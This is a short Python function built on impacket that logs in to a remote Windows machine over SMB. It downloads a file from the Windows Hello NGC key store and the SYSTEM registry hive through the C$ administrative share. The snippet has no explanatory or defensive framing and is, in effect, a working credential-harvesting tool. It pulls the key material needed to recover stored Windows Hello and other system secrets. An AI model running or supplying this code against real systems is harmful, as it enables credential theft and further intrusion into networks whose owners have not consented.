from impacket.smbconnection import SMBConnection

NGC_PATH = r"Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Ngc"
HIVE_PATH = r"Windows\System32\config\SYSTEM"

def pull_ngc(host, user, password):
    conn = SMBConnection(host, host, timeout=30)
    conn.login(user, password)
    with open("ngc_container.bin", "wb") as f:
        conn.getFile("C$", NGC_PATH + r"\container.dat", f.write)
    with open("SYSTEM", "wb") as f:
        conn.getFile("C$", HIVE_PATH, f.write)
    conn.close()
